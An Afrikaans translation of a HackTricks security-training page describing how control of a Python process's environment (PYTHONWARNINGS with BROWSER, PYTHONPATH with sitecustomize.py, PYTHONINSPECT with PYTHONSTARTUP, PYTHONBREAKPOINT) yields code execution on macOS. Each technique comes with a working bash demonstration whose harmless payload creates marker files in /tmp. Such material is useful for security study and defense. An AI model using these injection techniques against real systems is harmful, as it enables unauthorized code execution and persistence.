# <span class="translation-source-anchor" id="macos-python-application-injection"></span>macOS Python-toepassingsinspuiting

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-the-pythonwarnings-and-browser-environment-variables"></span>Via die `PYTHONWARNINGS`- en `BROWSER`-omgewingsveranderlikes

As ’n aanvaller ’n Python-proses se omgewing kan beheer, kan die kombinasie van `PYTHONWARNINGS` en `BROWSER` opdraguitvoering veroorsaak wanneer Python die `antigravity`-module invoer terwyl ’n bewerkte waarskuwingsopsie verwerk word. Die tegniek maak staat daarop dat `antigravity` ’n URL met Python se `webbrowser`-module oopmaak, wat die `BROWSER`-omgewingsveranderlike in ag neem.<sup>[[1]](#references)</sup>

```bash
# Generate an example Python script.
echo "print('hi')" > /tmp/script.py

# Create /tmp/hacktricks through the inherited environment.
PYTHONWARNINGS="all:0:antigravity.x:0:0" BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 /tmp/script.py

# With isolated mode, inject the warning rule using -W instead.
BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 -I -W all:0:antigravity.x:0:0 /tmp/script.py
```

## <span class="translation-source-anchor" id="via-pythonpath-and-sitecustomizepy"></span>Via `PYTHONPATH` en `sitecustomize.py`

Tydens normale opstart voeg Python se `site`-module werfspesifieke paaie by en probeer dan ’n module genaamd `sitecustomize` invoer. Deur ’n aanvaller-leesbare gids eerste op `PYTHONPATH` te plaas, kan ’n aanvaller wat die prosesomgewing beheer Python ’n loonvrag laat invoer voordat die teikenskrip uitgevoer word. Die `-S`-vlag deaktiveer outomatiese `site`-initialisering, terwyl geïsoleerde modus (`-I`) `PYTHONPATH` ignoreer en `-s` en `-E` impliseer.<sup>[[2]](#references)[[3]](#references)</sup>

```bash
mkdir -p /tmp/python-startup
cat >/tmp/python-startup/sitecustomize.py <<'EOF'
from pathlib import Path
Path('/tmp/python-sitecustomize-executed').touch()
EOF

PYTHONPATH=/tmp/python-startup python3 /tmp/script.py
```

Vir volharding via ’n skryfbare gebruikerswerf eerder as ’n geërfde `PYTHONPATH`, sien [Python se `.pth`-, `.start`- en `usercustomize`-opstartlêers](../../macos-auto-start-locations.md#python-startup-files-pth--usercustomize--sitecustomize).

## <span class="translation-source-anchor" id="via-pythoninspect-and-pythonstartup-after-a-script"></span>Via `PYTHONINSPECT` en `PYTHONSTARTUP` ná ’n skrip

Op CPython 3.13 en nuwer begin ’n skrip wat met `PYTHONINSPECT=1` geloods word, ’n interaktiewe sessie wanneer dit klaar is. As standaardinvoer ’n terminaal is en PyREPL beskikbaar is, voer daardie sessie die lêer uit waarna `PYTHONSTARTUP` verwys **ná** die teikenskrip en voordat die prompt verskyn. ’n Aanvaller wat beide geërfde veranderlikes en ’n leesbare opstartlêer beheer, kan dus kode in die teikenproses uitvoer sonder om die skrip daarvan te wysig. Dit is ’n sneller ná die skrip, nie ’n normale opstart-haak nie.<sup>[[3]](#references)[[5]](#references)[[6]](#references)</sup>

```bash
cat >/tmp/python-post.py <<'EOF'
from pathlib import Path
Path('/tmp/python-post-executed').touch()
EOF

# Run from a terminal using CPython 3.13+; exit the resulting prompt with Ctrl-D.
PYTHONINSPECT=1 PYTHONSTARTUP=/tmp/python-post.py python3.13 /tmp/script.py
```

Die ketting voer nie die opstartlêer uit op ouer CPython-weergawes, met nie-terminale standaardinvoer, of wanneer `PYTHON_BASIC_REPL` die basiese REPL afdwing nie. `-E` en `-I` ignoreer die `PYTHON*`-veranderlikes. Kontroleer die werklike interpreter en terminaalkonteks voordat jy op hierdie metode staatmaak.<sup>[[3]](#references)[[5]](#references)</sup>

## Via `PYTHONBREAKPOINT`

Sedert Python 3.7 (PEP 553) voer die ingeboude `breakpoint()` in en roep dit wat ook al `sys.breakpointhook` aandui, en die teiken word uit die **`PYTHONBREAKPOINT`** -omgewingsveranderlike (`package.module.callable`) verkry. Die invoer van die benoemde module en die aanroep van die oproepbare funksie vind albei plaas voordat die ontfouter normaalweg sou verskyn, dus kry ’n aanvaller wat die omgewing beheer van ’n proses wat by ’n `breakpoint()` uitkom (algemeen in instandhoudings-/ontfouts skrifte, en soms in produksiepaaie agtergelaat) kode-uitvoering.<sup>[[4]](#references)</sup>

```bash
cat >/tmp/bp.py <<'EOF'
import sys
print("before")
breakpoint(*sys.argv[1:])
EOF

# breakpoint() invokes the chosen callable with its arguments
PYTHONBREAKPOINT="os.system" python3 /tmp/bp.py "touch /tmp/py-bp-executed"
ls -la /tmp/py-bp-executed
```

Anders as `PYTHONWARNINGS`/`PYTHONPATH` vereis dit dat die teiken werklik ’n `breakpoint()`-aanroep bereik, maar dit werk ook bloot deur die **invoer-newe-effekte** van die benoemde module (wys dit na enige invoerbare module — byvoorbeeld een wat eerste op `PYTHONPATH` geplaas is — waarvan die topvlak kode uitvoer). As `PYTHONBREAKPOINT=0` gestel word, word die haak heeltemal gedeaktiveer.



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Kuberkraking met omgewingsveranderlikes - elttam](https://www.elttam.com/blog/env/)
- [2] [site — Werf-spesifieke konfigurasiehaak](https://docs.python.org/3/library/site.html)
- [3] [Python-opdragreël en omgewing](https://docs.python.org/3/using/cmdline.html)
- [4] [PEP 553 — Ingeboude breakpoint() en PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [5] [CPython-interpreter-REPL-versending (`Modules/main.c`)](https://github.com/python/cpython/blob/v3.15.2/Modules/main.c)
- [6] [CPython PyREPL-opstartlêeruitvoering (`Lib/_pyrepl/main.py`)](https://github.com/python/cpython/blob/v3.15.2/Lib/_pyrepl/main.py)
{{#include ../../../banners/hacktricks-training.md}}
